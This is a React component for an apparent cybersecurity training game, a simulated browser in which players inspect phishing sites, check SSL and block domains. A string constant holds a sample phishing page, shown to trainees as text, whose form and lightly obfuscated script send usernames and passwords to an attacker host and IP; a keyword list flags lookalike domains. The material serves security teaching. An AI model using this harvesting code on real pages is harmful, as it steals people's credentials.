import { useState } from 'react';
import { useGameStore } from '../../store/gameStore';
import { ToolWindow } from './ToolWindow';
import { levelContent } from '../../data/levelContent';

const SOURCE_SNIPPETS: Record<boolean, string> = {
  true: `<html>
<head>
  <title>Secure Company Portal</title>
  <!-- Malicious: Credentials sent to attacker -->
</head>
<body>
  <form action="http://collect.attacker-c2.ru/harvest" method="POST">
    <input name="username" type="text" placeholder="Username"/>
    <input name="password" type="password" placeholder="Password"/>
    <button type="submit">Sign In</button>
  </form>
  <script>
    /* Obfuscated exfiltration payload */
    var _0x4f2a = ["185.220.101.47","steal","/steal"];
    document.forms[0].addEventListener("submit", e => {
      fetch("http://"+_0x4f2a[0]+_0x4f2a[2], {
        method: "POST", body: new FormData(e.target)
      });
    });
  </script>
</body>
</html>`,
  false: `<html>
<head>
  <title>Official Company Portal</title>
  <meta charset="UTF-8">
</head>
<body>
  <div class="login-container">
    <img src="/assets/logo.svg" alt="Company Logo" />
    <form action="/api/auth/login" method="POST">
      <input name="username" type="text" placeholder="Employee ID"/>
      <input name="password" type="password" placeholder="Password"/>
      <button type="submit">Sign In Securely</button>
    </form>
    <p>Protected by company SSO</p>
  </div>
</body>
</html>`,
};

export function Browser() {
  const { currentLevel, performStep, addFeedback, completedObjectives } = useGameStore();
  const [url, setUrl] = useState('');
  const [visitedUrl, setVisitedUrl] = useState('');
  const [pageInfo, setPageInfo] = useState<{ title: string; ssl: boolean; suspicious: boolean; content: string } | null>(null);
  const [sourceVisible, setSourceVisible] = useState(false);
  const [blocked, setBlocked] = useState(false);

  if (!currentLevel) return null;
  const content = levelContent[currentLevel.id];

  const defaultUrl = content?.browserUrl ?? 'https://company.com';
  const levelSite = content?.browserSite;

  const tryStep = (stepIds: string[], msg: string, type: 'error' | 'info' | 'success' | 'warning' = 'info') => {
    for (const stepId of stepIds) {
      const obj = currentLevel.objectives.find(o => o.stepId === stepId);
      if (obj && !completedObjectives.has(obj.id)) {
        performStep(stepId, true, obj.id);
        addFeedback(msg, type);
        return;
      }
    }
  };

  const isSuspiciousUrl = (u: string) => {
    return u.includes('.ru') || u.includes('secure-verify') ||
      u.includes('login-secure') || u.includes('cornpany') ||
      u.includes('c0mpany') || u.includes('verify-now') ||
      u.includes('confirm-account') || u.includes('amydesk') ||
      u.includes('remote-fix') || u.includes('micros0ft');
  };

  const handleNavigate = (targetUrl?: string) => {
    const rawUrl = (targetUrl || url).trim();
    setVisitedUrl(rawUrl);
    setSourceVisible(false);
    setBlocked(false);

    // Check if it matches the level's URL
    if (levelSite && rawUrl && content?.browserUrl && rawUrl.includes(content.browserUrl.replace('https://', '').replace('http://', ''))) {
      setPageInfo(levelSite);
      tryStep(['openBrowser', 'visitSite', 'inspectPages'], 'Site loaded — inspect it carefully for signs of compromise.', 'info');
      if (levelSite.suspicious) {
        addFeedback(`⚠ Warning: "${rawUrl}" shows suspicious characteristics!`, 'warning');
      }
      return;
    }

    const suspicious = isSuspiciousUrl(rawUrl.toLowerCase());
    if (suspicious) {
      setPageInfo({
        title: `${rawUrl} [SUSPICIOUS]`,
        ssl: rawUrl.startsWith('https'),
        suspicious: true,
        content: 'This site is collecting credentials or serving malicious content.',
      });
      tryStep(['openBrowser', 'visitSite'], 'Suspicious site visited — analyze the source and SSL certificate.', 'warning');
    } else {
      setPageInfo({
        title: `${rawUrl} — Loaded`,
        ssl: rawUrl.startsWith('https') || !rawUrl.startsWith('http'),
        suspicious: false,
        content: 'This appears to be a legitimate website. Continue investigating suspicious URLs.',
      });
    }
  };

  const handleCheckSSL = () => {
    const sus = pageInfo?.suspicious ?? false;
    tryStep(
      ['checkCertificate', 'verifySSL', 'checkSecurity'],
      sus
        ? '🚨 SSL: INVALID / Self-signed / Mismatched CN — This site is NOT who it claims to be!'
        : '✓ SSL certificate valid — issued by trusted CA, expires in 89 days.',
      sus ? 'error' : 'success'
    );
  };

  const handleInspectSource = () => {
    setSourceVisible(true);
    const sus = pageInfo?.suspicious ?? false;
    tryStep(
      ['inspectSource', 'identifyInjection', 'findScripts', 'inspectPages', 'findPayload'],
      sus
        ? '🚨 Source reveals credential harvester — form submits to attacker C2 server!'
        : '✓ Source inspected — no obvious injection or malicious scripts found.',
      sus ? 'error' : 'info'
    );
  };

  const handleBlockDomain = () => {
    setBlocked(true);
    tryStep(
      ['blockDomain', 'cleanContent', 'removePayload', 'sanitize'],
      'Malicious domain blocked at DNS level. All users now protected — site unreachable.',
      'success'
    );
  };

  const handleInspectLinks = () => {
    const sus = pageInfo?.suspicious ?? false;
    tryStep(
      ['inspectLink', 'inspectLinks', 'checkLinks', 'analyzeLinks'],
      sus
        ? '🚨 Outbound links redirect to credential harvesting and malware distribution domains!'
        : '✓ Links on this page appear to point to legitimate resources.',
      sus ? 'error' : 'info'
    );
  };

  const quickLinks = [defaultUrl, 'https://company.com'];
  const uniqueLinks = [...new Set(quickLinks)].slice(0, 3);

  return (
    <ToolWindow
      id="browser"
      title="SECURE BROWSER — CyberVerse Navigator v5"
      icon="🌐"
      defaultPosition={{ x: 140, y: 80 }}
      defaultWidth={580}
      defaultHeight={430}
    >
      <div style={{ fontFamily: 'monospace', height: '100%', display: 'flex', flexDirection: 'column' }}>
        {/* Address bar */}
        <div style={{
          padding: '6px 10px',
          borderBottom: '1px solid rgba(0,255,65,0.2)',
          display: 'flex', gap: 6, alignItems: 'center',
          background: 'rgba(0,255,65,0.02)',
        }}>
          <span style={{ color: visitedUrl && pageInfo ? (pageInfo.ssl ? '#00ff41' : '#ff6600') : 'rgba(0,255,65,0.3)', fontSize: 14, flexShrink: 0 }}>
            {visitedUrl && pageInfo ? (pageInfo.ssl ? '🔒' : '🔓') : '🌐'}
          </span>
          <input
            value={url}
            onChange={e => setUrl(e.target.value)}
            onKeyDown={e => e.key === 'Enter' && handleNavigate()}
            placeholder="Enter URL to analyze..."
            style={{
              background: 'transparent', border: 'none', outline: 'none',
              color: '#00ff41', fontSize: 12, fontFamily: 'monospace', flex: 1,
            }}
          />
          <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 12px', letterSpacing: 1, flexShrink: 0 }} onClick={() => handleNavigate()}>
            GO
          </button>
        </div>

        {/* Bookmarks */}
        <div style={{ padding: '5px 10px', borderBottom: '1px solid rgba(0,255,65,0.08)', display: 'flex', gap: 6, flexWrap: 'wrap' }}>
          {uniqueLinks.map(site => (
            <button
              key={site}
              style={{
                background: 'none', border: '1px solid rgba(0,255,65,0.18)', color: 'rgba(0,255,65,0.45)',
                padding: '2px 8px', fontSize: 10, cursor: 'pointer', fontFamily: 'monospace', maxWidth: 200,
                overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap',
              }}
              onClick={() => { setUrl(site); handleNavigate(site); }}
            >
              {site.replace('https://', '').replace('http://', '').substring(0, 28)}
            </button>
          ))}
        </div>

        {/* Page content */}
        <div style={{ flex: 1, overflowY: 'auto', padding: 14 }}>
          {!visitedUrl ? (
            <div style={{ color: 'rgba(0,255,65,0.28)', fontSize: 13, textAlign: 'center', marginTop: 40 }}>
              <div style={{ fontSize: 36, marginBottom: 12 }}>🌐</div>
              Enter a URL or click a bookmark above to analyze
            </div>
          ) : blocked ? (
            <div style={{ textAlign: 'center', padding: 30 }}>
              <div style={{ color: '#ff0000', fontSize: 28, marginBottom: 12 }}>🚫</div>
              <div style={{ color: '#ff0000', fontSize: 16, fontWeight: 700, letterSpacing: 2 }}>DOMAIN BLOCKED</div>
              <div style={{ color: 'rgba(255,0,0,0.5)', fontSize: 12, marginTop: 10 }}>
                This domain has been blocked by CyberVerse DNS firewall.<br />
                Reason: Identified as {pageInfo?.suspicious ? 'malicious / phishing site' : 'suspicious domain'}.<br />
                All user requests are now redirected safely.
              </div>
            </div>
          ) : (
            <>
              <div style={{ marginBottom: 10 }}>
                <div style={{ color: '#00ff41', fontSize: 14, fontWeight: 700, marginBottom: 6 }}>{pageInfo?.title}</div>
                <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                  <span style={{
                    border: `1px solid ${pageInfo?.ssl ? 'rgba(0,255,65,0.4)' : 'rgba(255,0,0,0.5)'}`,
                    color: pageInfo?.ssl ? '#00ff41' : '#ff0000',
                    padding: '2px 8px', fontSize: 10, letterSpacing: 1,
                  }}>
                    {pageInfo?.ssl ? '🔒 HTTPS/TLS' : '🔓 NO ENCRYPTION'}
                  </span>
                  {pageInfo?.suspicious && (
                    <span style={{ border: '1px solid rgba(255,102,0,0.5)', color: '#ff6600', padding: '2px 8px', fontSize: 10, letterSpacing: 1 }}>
                      ⚠ SUSPICIOUS
                    </span>
                  )}
                </div>
              </div>

              {sourceVisible ? (
                <pre style={{
                  color: '#00ff41', fontSize: 10, background: '#070707',
                  padding: 12, border: '1px solid rgba(0,255,65,0.2)',
                  overflow: 'auto', maxHeight: 230, lineHeight: 1.5,
                }}>
                  {SOURCE_SNIPPETS[!!pageInfo?.suspicious]}
                </pre>
              ) : (
                <div style={{
                  border: `1px solid ${pageInfo?.suspicious ? 'rgba(255,102,0,0.3)' : 'rgba(0,255,65,0.15)'}`,
                  padding: 14,
                  background: pageInfo?.suspicious ? 'rgba(255,102,0,0.04)' : 'rgba(0,255,65,0.02)',
                  marginTop: 8,
                }}>
                  {pageInfo?.suspicious ? (
                    <>
                      <div style={{ color: '#ff6600', fontSize: 13, marginBottom: 10 }}>{pageInfo.content}</div>
                      <div style={{ border: '1px solid rgba(255,0,0,0.2)', padding: '12px 16px', background: 'rgba(255,0,0,0.03)' }}>
                        <div style={{ color: 'rgba(0,255,65,0.4)', fontSize: 10, letterSpacing: 2, marginBottom: 8 }}>PAGE CONTENT PREVIEW</div>
                        <div style={{ color: 'rgba(255,255,255,0.3)', fontSize: 11 }}>
                          [Username input field]<br />
                          [Password input field]<br />
                          [Submit button: "Sign In Securely"]<br />
                          <span style={{ color: '#ff6600' }}>→ DO NOT ENTER CREDENTIALS ON THIS PAGE</span>
                        </div>
                      </div>
                    </>
                  ) : (
                    <div style={{ color: 'rgba(0,255,65,0.7)', fontSize: 12, lineHeight: 1.6 }}>{pageInfo?.content}</div>
                  )}
                </div>
              )}
            </>
          )}
        </div>

        {/* Action bar */}
        {visitedUrl && !blocked && (
          <div style={{ padding: '6px 10px', borderTop: '1px solid rgba(0,255,65,0.15)', display: 'flex', flexWrap: 'wrap', gap: 6 }}>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleCheckSSL}>CHECK SSL</button>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleInspectSource}>
              {sourceVisible ? 'HIDE SOURCE' : 'VIEW SOURCE'}
            </button>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleInspectLinks}>INSPECT LINKS</button>
            {pageInfo?.suspicious && (
              <button className="cyber-btn cyber-btn-red" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleBlockDomain}>
                🚫 BLOCK DOMAIN
              </button>
            )}
          </div>
        )}
      </div>
    </ToolWindow>
  );
}
